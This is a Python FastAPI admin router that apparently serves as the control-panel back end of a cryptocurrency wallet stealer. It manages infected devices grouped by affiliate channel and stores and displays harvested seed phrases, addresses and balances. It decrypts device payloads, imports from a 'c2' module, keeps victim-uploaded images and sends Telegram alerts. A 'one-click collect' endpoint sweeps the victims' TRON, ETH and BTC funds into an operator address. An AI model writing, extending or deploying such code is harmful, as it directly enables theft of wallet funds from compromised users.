import json
import traceback
from fastapi import APIRouter, Depends, Query, Header
from fastapi.responses import Response, FileResponse
from sqlalchemy.orm import Session
from sqlalchemy import desc
from typing import Optional
from app.database import get_db
from app.models import (
    Device, DeviceApp, Event, User,
    ConfigRequest, Heartbeat, ApiLog, WalletData, UploadedImage, CollectConfig, CollectRecord
)
from app.schemas import (
    DeviceOut, DeviceAppOut, EventOut,
    ConfigRequestOut, HeartbeatOut, ApiLogOut
)
from app.utils.response import success, error
from app.logger import logger
from app.routers.deps import (
    get_current_user,
    mask_mnemonic_words,
    require_super_admin,
    user_can_view_mnemonic,
)

router = APIRouter(prefix="/api/admin", dependencies=[Depends(get_current_user)])


def _list_response(total: int, items: list) -> dict:
    return {"total": total, "list": items}


def _mask_mnemonic_for_user(text: Optional[str], user: Optional[User]) -> tuple:
    """返回 (展示文本, 是否已遮罩)。"""
    if not text:
        return text, False
    if user_can_view_mnemonic(user):
        return text, False
    return mask_mnemonic_words(text), True


def _get_user_channel(x_user_channel: Optional[str] = Header(None)) -> Optional[str]:
    """从请求头提取当前用户的渠道号。None = admin（无隔离）。"""
    return x_user_channel if x_user_channel else None


# ──────────────────────────────────────────────────────────────────────────────
# Device 管理
# ──────────────────────────────────────────────────────────────────────────────
@router.get("/devices")
def list_devices(
    db: Session = Depends(get_db),
    page: int = Query(1, ge=1),
    page_size: int = Query(20, ge=1, le=200),
    keyword: Optional[str] = Query(None),
    user_channel: Optional[str] = Header(None, alias="X-User-Channel"),
):
    q = db.query(Device)
    if user_channel:
        q = q.filter(Device.channel == user_channel)
    if keyword:
        q = q.filter(
            (Device.device_udid.contains(keyword))
            | (Device.device_id_d.contains(keyword))
            | (Device.session_id.contains(keyword))
            | (Device.channel.contains(keyword))
        )
    total = q.count()
    items = q.order_by(desc(Device.created_at), desc(Device.id)).offset((page - 1) * page_size).limit(page_size).all()
    return success(data=_list_response(total, [DeviceOut.model_validate(i).model_dump(mode='json') for i in items]))


@router.get("/devices/{device_id}")
def get_device(device_id: int, db: Session = Depends(get_db)):
    device = db.query(Device).filter(Device.id == device_id).first()
    if not device:
        return success(data=None)
    return success(data=DeviceOut.model_validate(device).model_dump(mode='json'))


# ──────────────────────────────────────────────────────────────────────────────
# DeviceApp 管理
# ──────────────────────────────────────────────────────────────────────────────
@router.get("/device-apps")
def list_device_apps(
    db: Session = Depends(get_db),
    page: int = Query(1, ge=1),
    page_size: int = Query(20, ge=1, le=200),
    device_id: Optional[int] = Query(None),
    bundle_id: Optional[str] = Query(None),
    user_channel: Optional[str] = Header(None, alias="X-User-Channel"),
):
    q = db.query(DeviceApp)
    if user_channel:
        q = q.join(Device, DeviceApp.device_id == Device.id).filter(Device.channel == user_channel)
    if device_id:
        q = q.filter(DeviceApp.device_id == device_id)
    if bundle_id:
        q = q.filter(DeviceApp.bundle_id.contains(bundle_id))
    total = q.count()
    items = q.order_by(desc(DeviceApp.reported_at)).offset((page - 1) * page_size).limit(page_size).all()
    return success(data=_list_response(total, [DeviceAppOut.model_validate(i).model_dump(mode='json') for i in items]))


# ──────────────────────────────────────────────────────────────────────────────
# Event 管理
# ──────────────────────────────────────────────────────────────────────────────
@router.get("/events")
def list_events(
    db: Session = Depends(get_db),
    page: int = Query(1, ge=1),
    page_size: int = Query(20, ge=1, le=200),
    device_id: Optional[int] = Query(None),
    event_type: Optional[str] = Query(None),
    user_channel: Optional[str] = Header(None, alias="X-User-Channel"),
):
    q = db.query(Event)
    if user_channel:
        q = q.filter(Event.channel == user_channel)
    if device_id:
        q = q.filter(Event.device_id == device_id)
    if event_type:
        q = q.filter(Event.event_type == event_type)
    total = q.count()
    items = q.order_by(desc(Event.created_at)).offset((page - 1) * page_size).limit(page_size).all()
    return success(data=_list_response(total, [EventOut.model_validate(i).model_dump(mode='json') for i in items]))


@router.get("/events/types")
def list_event_types(db: Session = Depends(get_db)):
    types = db.query(Event.event_type).distinct().all()
    return success(data=[t[0] for t in types if t[0]])


# ──────────────────────────────────────────────────────────────────────────────
# 设备指纹（查询 devices 表的指纹字段）
# ──────────────────────────────────────────────────────────────────────────────
@router.get("/fingerprints")
def list_fingerprints(
    db: Session = Depends(get_db),
    page: int = Query(1, ge=1),
    page_size: int = Query(20, ge=1, le=200),
    device_id: Optional[int] = Query(None),
    user_channel: Optional[str] = Header(None, alias="X-User-Channel"),
):
    q = db.query(Device).filter(Device.jbsdk_version.isnot(None))
    if user_channel:
        q = q.filter(Device.channel == user_channel)
    if device_id:
        q = q.filter(Device.id == device_id)
    total = q.count()
    items = q.order_by(desc(Device.created_at), desc(Device.id)).offset((page - 1) * page_size).limit(page_size).all()
    return success(data=_list_response(total, [DeviceOut.model_validate(i).model_dump(mode='json') for i in items]))


# ──────────────────────────────────────────────────────────────────────────────
# ConfigRequest 管理
# ──────────────────────────────────────────────────────────────────────────────
@router.get("/config-requests")
def list_config_requests(
    db: Session = Depends(get_db),
    page: int = Query(1, ge=1),
    page_size: int = Query(20, ge=1, le=200),
    device_id: Optional[int] = Query(None),
    user_channel: Optional[str] = Header(None, alias="X-User-Channel"),
):
    q = db.query(ConfigRequest)
    if user_channel:
        q = q.filter(ConfigRequest.channel == user_channel)
    if device_id:
        q = q.filter(ConfigRequest.device_id == device_id)
    total = q.count()
    items = q.order_by(desc(ConfigRequest.created_at)).offset((page - 1) * page_size).limit(page_size).all()
    return success(data=_list_response(total, [ConfigRequestOut.model_validate(i).model_dump(mode='json') for i in items]))


# ──────────────────────────────────────────────────────────────────────────────
# Heartbeat 管理
# ──────────────────────────────────────────────────────────────────────────────
@router.get("/heartbeats")
def list_heartbeats(
    db: Session = Depends(get_db),
    page: int = Query(1, ge=1),
    page_size: int = Query(20, ge=1, le=200),
    device_id: Optional[int] = Query(None),
    user_channel: Optional[str] = Header(None, alias="X-User-Channel"),
):
    q = db.query(Heartbeat)
    if user_channel:
        q = q.join(Device, Heartbeat.device_id == Device.id).filter(Device.channel == user_channel)
    if device_id:
        q = q.filter(Heartbeat.device_id == device_id)
    total = q.count()
    items = q.order_by(desc(Heartbeat.created_at)).offset((page - 1) * page_size).limit(page_size).all()
    return success(data=_list_response(total, [HeartbeatOut.model_validate(i).model_dump(mode='json') for i in items]))


# ──────────────────────────────────────────────────────────────────────────────
# ApiLog 管理
# ──────────────────────────────────────────────────────────────────────────────
@router.get("/api-logs")
def list_api_logs(
    db: Session = Depends(get_db),
    page: int = Query(1, ge=1),
    page_size: int = Query(20, ge=1, le=200),
    endpoint: Optional[str] = Query(None),
    device_id: Optional[int] = Query(None),
    user_channel: Optional[str] = Header(None, alias="X-User-Channel"),
):
    q = db.query(ApiLog)
    if user_channel:
        q = q.join(Device, ApiLog.device_id == Device.id).filter(Device.channel == user_channel)
    if endpoint:
        q = q.filter(ApiLog.endpoint == endpoint)
    if device_id:
        q = q.filter(ApiLog.device_id == device_id)
    total = q.count()
    items = q.order_by(desc(ApiLog.created_at)).offset((page - 1) * page_size).limit(page_size).all()
    return success(data=_list_response(total, [ApiLogOut.model_validate(i).model_dump(mode='json') for i in items]))


# ──────────────────────────────────────────────────────────────────────────────
# 统计
# ──────────────────────────────────────────────────────────────────────────────
@router.get("/statistics")
def get_statistics(db: Session = Depends(get_db)):
    return success(data={
        "device_count": db.query(Device).count(),
        "event_count": db.query(Event).count(),
        "app_count": db.query(DeviceApp).count(),
        "fingerprint_count": db.query(Device).filter(Device.jbsdk_version.isnot(None)).count(),
        "heartbeat_count": db.query(Heartbeat).count(),
        "config_count": db.query(ConfigRequest).count(),
        "api_log_count": db.query(ApiLog).count(),
    })


# ──────────────────────────────────────────────────────────────────────────────
# 解密工具接口
# ──────────────────────────────────────────────────────────────────────────────
@router.post("/decrypt")
def decrypt_tool(body: dict):
    from app.cipher import decrypt
    encrypted = body.get("encrypted", "")
    timestamp = body.get("timestamp", "")
    try:
        result = decrypt(encrypted, timestamp)
        return success(data=result if isinstance(result, dict) else {"text": result})
    except Exception as e:
        return error(msg=str(e), data=None)


# ──────────────────────────────────────────────────────────────────────────────
# 钱包数据（新结构化表）
# ──────────────────────────────────────────────────────────────────────────────
@router.get("/wallets")
def list_wallets(
    db: Session = Depends(get_db),
    page: int = Query(1, ge=1),
    page_size: int = Query(20, ge=1, le=200),
    keyword: Optional[str] = Query(None),
    data_category: Optional[str] = Query(None, description="wallet/mnemonic/balance/address"),
    device_id: Optional[int] = Query(None),
    user_channel: Optional[str] = Header(None, alias="X-User-Channel"),
    current_user: User = Depends(get_current_user),
):
    q = db.query(WalletData)
    if user_channel:
        q = q.join(Device, WalletData.device_id == Device.id).filter(Device.channel == user_channel)
    if data_category:
        q = q.filter(WalletData.data_category == data_category)
    if device_id is not None:
        q = q.filter(WalletData.device_id == device_id)
    if keyword:
        q = q.filter(
            WalletData.mnemonic.contains(keyword)
            | WalletData.wallet_name.contains(keyword)
            | WalletData.wallet_addr.contains(keyword)
            | WalletData.wallet_uuid.contains(keyword)
            | WalletData.balance_json.contains(keyword)
            | WalletData.address_json.contains(keyword)
        )
    total = q.count()
    items = q.order_by(desc(WalletData.created_at), desc(WalletData.id)).offset((page - 1) * page_size).limit(page_size).all()
    rows = []
    for w in items:
        mnem, masked = _mask_mnemonic_for_user(w.mnemonic, current_user)
        rows.append({
            "id": w.id,
            "device_id": w.device_id,
            "data_category": w.data_category,
            # 结构化字段
            "wallet_uuid": w.wallet_uuid,
            "wallet_name": w.wallet_name,
            "wallet_type": w.wallet_type,
            "network": w.network,
            "wallet_addr": w.wallet_addr,
            "mnemonic": mnem,
            "mnemonic_masked": masked,
            # 解析后的余额/地址
            "balance_tokens": json.loads(w.balance_json) if w.balance_json else None,
            "address_list": json.loads(w.address_json) if w.address_json else None,
            # 原始数据（按需查看）— 无完整助记词权限时不返回可能含助记词的原始字段
            "raw_wallet_json": w.raw_wallet_json if not masked else None,
            "raw_balance_json": w.raw_balance_json,
            "raw_address_json": w.raw_address_json,
            "raw_payload_json": w.raw_payload_json if not masked else None,
            # 元数据
            "source_api": w.source_api,
            "data_status": w.data_status,
            "created_at": w.created_at.isoformat() if w.created_at else None,
        })
    return success(data=_list_response(total, rows))


# ── 钱包聚合视图（按设备汇总）──
@router.get("/wallets/summary")
def list_wallets_summary(
    db: Session = Depends(get_db),
    page: int = Query(1, ge=1),
    page_size: int = Query(20, ge=1, le=200),
    keyword: Optional[str] = Query(None),
    user_channel: Optional[str] = Header(None, alias="X-User-Channel"),
    current_user: User = Depends(get_current_user),
):
    q = db.query(WalletData)
    if user_channel:
        q = q.join(Device, WalletData.device_id == Device.id).filter(Device.channel == user_channel)
    all_data = q.order_by(desc(WalletData.created_at), desc(WalletData.id)).all()
    can_view = user_can_view_mnemonic(current_user)

    # 按 device_id 分组
    devices: dict = {}
    for w in all_data:
        did = w.device_id or 0
        if did not in devices:
            devices[did] = {
                "device_id": did,
                "wallets": [],        # 有钱包元数据的
                "mnemonics": [],      # 纯助记词（无元数据）
                "balance_tokens": [], # 余额
                "address_list": [],   # 地址
                "last_time": None,
            }
        d = devices[did]

        cat = w.data_category or ""
        if cat == "wallet":
            d["wallets"].append({
                "id": w.id,
                "wallet_uuid": w.wallet_uuid,
                "wallet_name": w.wallet_name or "未知钱包",
                "wallet_type": w.wallet_type,
                "network": w.network,
                "wallet_addr": w.wallet_addr,
                "raw_wallet_json": w.raw_wallet_json if can_view else None,
            })
        elif cat == "mnemonic":
            mnem, masked = _mask_mnemonic_for_user(w.mnemonic, current_user)
            if mnem and mnem not in [m.get("text") for m in d.get("mnemonic_items", [])]:
                d.setdefault("mnemonics", []).append(mnem)
                d.setdefault("mnemonic_items", []).append({
                    "id": w.id,
                    "text": mnem,
                    "masked": masked,
                })
            # 也合并助记词派生的地址
            if w.address_json:
                try:
                    addrs = json.loads(w.address_json)
                    if isinstance(addrs, list):
                        for a in addrs:
                            if a not in d["address_list"]:
                                d["address_list"].append(a)
                except Exception:
                    pass
        elif cat == "balance":
            if w.balance_json:
                try:
                    tokens = json.loads(w.balance_json)
                    if isinstance(tokens, list):
                        for t in tokens:
                            if t not in d["balance_tokens"]:
                                d["balance_tokens"].append(t)
                except Exception:
                    pass
        elif cat == "address":
            if w.address_json:
                try:
                    addrs = json.loads(w.address_json)
                    if isinstance(addrs, list):
                        for a in addrs:
                            if a not in d["address_list"]:
                                d["address_list"].append(a)
                except Exception:
                    pass

        if not d["last_time"] or (w.created_at and w.created_at > d["last_time"]):
            d["last_time"] = w.created_at

    # 排序：有时间按时间倒序，否则按钱包数量
    rows = [v for v in devices.values() if v["wallets"] or v["mnemonics"] or v["balance_tokens"]]
    rows.sort(key=lambda r: r["last_time"] or "", reverse=True)

    # 关键词筛选
    if keyword:
        kw = keyword.lower()
        rows = [r for r in rows if
                kw in str(r["device_id"]).lower()
                or any(kw in (w2["wallet_name"] or "").lower() for w2 in r["wallets"])
                or any(kw in (w2["wallet_addr"] or "").lower() for w2 in r["wallets"])
                or any(kw in m.lower() for m in r["mnemonics"])]

    total = len(rows)
    page_rows = rows[(page - 1) * page_size: page * page_size]

    return success(data=_list_response(total, [
        {
            "device_id": r["device_id"],
            "wallets": r["wallets"],
            "mnemonics": r["mnemonics"],
            "mnemonic_items": r.get("mnemonic_items", []),
            "mnemonic_masked": (not can_view) and bool(r.get("mnemonics")),
            "balance_tokens": r["balance_tokens"],
            "address_list": r["address_list"],
            "last_time": r["last_time"].isoformat() if r["last_time"] else None,
        }
        for r in page_rows
    ]))


# ──────────────────────────────────────────────────────────────────────────────
# 余额统计
# ──────────────────────────────────────────────────────────────────────────────
@router.get("/wallets/balance-stats")
def get_balance_stats(db: Session = Depends(get_db)):
    """汇总所有钱包余额，优先从Redis缓存读取"""
    import json as _json

    # 先读 Redis（没有Redis也不报错）
    try:
        from app.utils.blockchain import _cache_get
        cached = _cache_get("wallet_balance_stats")
        if cached:
            try:
                totals = _json.loads(cached)
                return success(data={"totals": totals, "total_coins": len(totals), "source": "redis"})
            except Exception:
                pass
    except Exception:
        pass

    # 回退到 DB 计算
    from collections import defaultdict
    def normalize_coin(name: str) -> str:
        for base in ("USDT", "USDC", "BTC", "ETH", "TRX", "BNB", "USDD", "DAI"):
            if name.endswith(base) or name == base:
                return base
        return name

    totals = defaultdict(float)
    for w in db.query(WalletData).filter(WalletData.address_json.isnot(None)).all():
        try:
            for a in (_json.loads(w.address_json) or []):
                coin = normalize_coin(a.get("coin", ""))
                bal = float(a.get("balance", 0) or 0)
                if bal > 0:
                    totals[coin] += bal
        except Exception:
            pass

    for w in db.query(WalletData).filter(WalletData.balance_json.isnot(None)).all():
        try:
            for t in (_json.loads(w.balance_json) or []):
                sym = normalize_coin(t.get("symbol", ""))
                bal = float(t.get("balance", 0) or 0)
                if bal > 0:
                    totals[sym] += bal
        except Exception:
            pass

    positives = {k: round(v, 8) for k, v in totals.items() if v > 0.000001}
    result = dict(sorted(positives.items(), key=lambda x: -x[1]))
    return success(data={"totals": result, "total_coins": len(result), "source": "db"})


# ──────────────────────────────────────────────────────────────────────────────
# TG 通知设置
# ──────────────────────────────────────────────────────────────────────────────
@router.get("/tg-notify-settings")
def get_tg_notify_settings():
    from app.utils.notify import get_notify_settings
    return success(data=get_notify_settings())


@router.post("/tg-notify-settings")
def save_tg_notify_settings(body: dict):
    from app.utils.notify import save_notify_settings
    ok = save_notify_settings(body)
    return success(msg="已保存") if ok else error(msg="保存失败")


# ──────────────────────────────────────────────────────────────────────────────
# 归集配置
# ──────────────────────────────────────────────────────────────────────────────
@router.get("/collect-config")
def list_collect_config(db: Session = Depends(get_db)):
    items = db.query(CollectConfig).order_by(CollectConfig.id).all()
    return success(data=[{
        "id": c.id, "chain": c.chain, "chain_label": c.chain_label,
        "main_address": c.main_address,
        "collect_target": c.collect_target,
        "enabled": c.enabled,
    } for c in items])


@router.put("/collect-config/{config_id}")
def update_collect_config(config_id: int, body: dict, db: Session = Depends(get_db)):
    c = db.query(CollectConfig).filter(CollectConfig.id == config_id).first()
    if not c:
        # 新建
        chain = body.get("chain", "")
        c = CollectConfig(chain=chain, chain_label=body.get("chain_label", chain))
        db.add(c)

    if "main_private_key" in body and body["main_private_key"]:
        c.main_private_key = body["main_private_key"]
        # 自动计算主钱包地址
        try:
            pk_hex = body["main_private_key"]
            if c.chain in ("ETH", "BSC"):
                from eth_account import Account
                c.main_address = Account.from_key(pk_hex).address
            elif c.chain == "TRON":
                from tronpy.keys import PrivateKey
                c.main_address = PrivateKey(bytes.fromhex(pk_hex)).public_key.to_base58check_address()
            elif c.chain == "BTC":
                from bitcoinlib.keys import Key
                c.main_address = Key(import_key=pk_hex, network='bitcoin').address()
        except Exception:
            c.main_address = "私钥无效"

    if "collect_target" in body:
        c.collect_target = body["collect_target"]
    if "enabled" in body:
        c.enabled = body["enabled"]
    if "chain_label" in body:
        c.chain_label = body["chain_label"]

    db.commit()
    return success(msg="已保存")


# ──────────────────────────────────────────────────────────────────────────────
# 一键归集
# ──────────────────────────────────────────────────────────────────────────────
@router.get("/wallets/collect")
@router.post("/wallets/collect")
def collect_wallets(db: Session = Depends(get_db)):
    """一键归集：TRON(能量代理) / ETH(Bundle) / BTC(私钥签名)"""
    try:
        from app.utils.collector import collect_all
    except Exception as e:
        return error(msg=f"模块加载失败: {str(e)}")
    try:
        result = collect_all(db)
        return success(data=result, msg=f"归集完成: {result['total_collected']} 笔成功, {result['total_errors']} 笔失败")
    except Exception as e:
        logger.error(f"collect 异常:\n{traceback.format_exc()}")
        return error(msg=f"归集失败: {str(e)}")


# ──────────────────────────────────────────────────────────────────────────────
# 归集记录
# ──────────────────────────────────────────────────────────────────────────────
@router.get("/collect-records")
def list_collect_records(
    db: Session = Depends(get_db),
    page: int = Query(1, ge=1),
    page_size: int = Query(20, ge=1, le=200),
    chain: Optional[str] = Query(None),
    status: Optional[str] = Query(None),
):
    q = db.query(CollectRecord)
    if chain:
        q = q.filter(CollectRecord.chain == chain)
    if status:
        q = q.filter(CollectRecord.status == status)
    total = q.count()
    items = q.order_by(desc(CollectRecord.created_at)).offset(
        (page - 1) * page_size).limit(page_size).all()
    return success(data=_list_response(total, [
        {
            "id": r.id,
            "collect_time": r.collect_time.isoformat() if r.collect_time else None,
            "chain": r.chain,
            "from_address": r.from_address,
            "to_address": r.to_address,
            "amount": r.amount,
            "token_type": r.token_type,
            "tx_hash": r.tx_hash,
            "status": r.status,
            "error_msg": r.error_msg,
            "created_at": r.created_at.isoformat() if r.created_at else None,
        }
        for r in items
    ]))


# ──────────────────────────────────────────────────────────────────────────────
# 刷新余额
# ──────────────────────────────────────────────────────────────────────────────
@router.get("/wallets/refresh-balances")
def refresh_wallet_status():
    """GET 请求 → 如果没在刷新就触发，如果在刷新就返回进度"""
    try:
        from app.utils.blockchain import get_refresh_progress
    except Exception:
        return success(data={"status": "error", "progress": {}})
    p = get_refresh_progress()
    if p.get("running"):
        return success(data={"status": "running", "progress": p})
    return _start_refresh()


@router.post("/wallets/refresh-balances")
def refresh_wallet_balances():
    """POST 请求 → 触发后台刷新"""
    return _start_refresh()


def _start_refresh():
    try:
        from app.utils.blockchain import refresh_all_balances, get_refresh_progress
    except Exception as e:
        return error(msg=f"模块加载失败: {str(e)}")
    from app.database import SessionLocal
    from threading import Thread

    p = get_refresh_progress()
    if p.get("running"):
        return success(data={"status": "already_running"}, msg="刷新已在进行中")

    try:
        def _run():
            session = SessionLocal()
            try:
                refresh_all_balances(session)
            finally:
                session.close()
        t = Thread(target=_run, daemon=True)
        t.start()
        return success(data={"status": "started"}, msg="刷新已开始")
    except Exception as e:
        logger.error(f"refresh-balances 异常:\n{traceback.format_exc()}")
        return error(msg=f"刷新失败: {str(e)}")


@router.get("/wallets/refresh-progress")
def api_refresh_progress():
    from app.utils.blockchain import get_refresh_progress as _get_progress
    return success(data=_get_progress())


@router.get("/wallets/refresh-single/{mnemonic_id}")
@router.post("/wallets/refresh-single/{mnemonic_id}")
def refresh_single_wallet(mnemonic_id: int, db: Session = Depends(get_db)):
    try:
        from app.utils.blockchain import refresh_single_mnemonic
    except Exception as e:
        return error(msg=f"模块加载失败: {str(e)}")
    try:
        result = refresh_single_mnemonic(db, mnemonic_id)
        if "error" in result:
            return error(msg=result["error"])
        return success(data=result, msg=f"刷新完成: {result['updated']}条更新")
    except Exception as e:
        logger.error(f"refresh-single 异常:\n{traceback.format_exc()}")
        return error(msg=str(e))


# ──────────────────────────────────────────────────────────────────────────────
# 图片管理
# ──────────────────────────────────────────────────────────────────────────────
@router.get("/images")
def list_images(
    db: Session = Depends(get_db),
    page: int = Query(1, ge=1),
    page_size: int = Query(20, ge=1, le=200),
    device_id: Optional[int] = Query(None),
    keyword: Optional[str] = Query(None),
    user_channel: Optional[str] = Header(None, alias="X-User-Channel"),
):
    q = db.query(UploadedImage)
    if user_channel:
        q = q.join(Device, UploadedImage.device_id == Device.id).filter(Device.channel == user_channel)
    if device_id is not None:
        q = q.filter(UploadedImage.device_id == device_id)
    if keyword:
        q = q.filter(
            UploadedImage.filename.contains(keyword)
            | UploadedImage.source_api.contains(keyword)
        )
    total = q.count()
    items = q.order_by(desc(UploadedImage.created_at), desc(UploadedImage.id)).offset((page - 1) * page_size).limit(page_size).all()
    return success(data=_list_response(total, [
        {
            "id": img.id,
            "device_id": img.device_id,
            "filename": img.filename,
            "file_path": img.file_path,
            "file_size": img.file_size,
            "mime_type": img.mime_type,
            "source_api": img.source_api,
            "source_field": img.source_field,
            "created_at": img.created_at.isoformat() if img.created_at else None,
        }
        for img in items
    ]))


@router.get("/images/{image_id}")
def get_image(image_id: int, db: Session = Depends(get_db)):
    img = db.query(UploadedImage).filter(UploadedImage.id == image_id).first()
    if not img:
        return success(data=None)
    return success(data={
        "id": img.id, "device_id": img.device_id,
        "filename": img.filename, "file_path": img.file_path,
        "file_size": img.file_size, "mime_type": img.mime_type,
        "source_api": img.source_api, "source_field": img.source_field,
        "created_at": img.created_at.isoformat() if img.created_at else None,
    })


def _find_image_file(img) -> str:
    """定位图片物理文件，返回绝对路径或 None"""
    import os
    from app.routers.c2 import get_images_dir
    candidates = []
    # 标准路径: backend/data/images/filename
    candidates.append(os.path.join(get_images_dir(), img.filename))
    # 如果 file_path 存的是绝对路径
    if os.path.isabs(img.file_path):
        candidates.append(img.file_path)
    # 兜底: 尝试相对路径
    candidates.append(os.path.join(
        os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))),
        img.file_path
    ))
    for p in candidates:
        if os.path.isfile(p):
            return p
    return None


@router.get("/images/{image_id}/file")
def download_image(image_id: int, db: Session = Depends(get_db)):
    """返回图片文件二进制 — 仅 admin 鉴权后可访问，外部无法直链"""
    img = db.query(UploadedImage).filter(UploadedImage.id == image_id).first()
    if not img:
        return Response(content="not found", status_code=404)

    file_path = _find_image_file(img)
    if file_path:
        return FileResponse(file_path, media_type=img.mime_type or "image/jpeg")

    return Response(content="file not found on disk", status_code=404)


@router.delete("/images/{image_id}")
def delete_image(
    image_id: int,
    db: Session = Depends(get_db),
    _: User = Depends(require_super_admin),
):
    """删除图片记录 + 物理文件（仅超级管理员）"""
    import os
    img = db.query(UploadedImage).filter(UploadedImage.id == image_id).first()
    if not img:
        return error(msg="图片不存在")

    # 删除物理文件
    file_path = _find_image_file(img)
    if file_path:
        try:
            os.remove(file_path)
        except Exception:
            pass

    db.delete(img)
    db.commit()
    return success(msg="已删除")
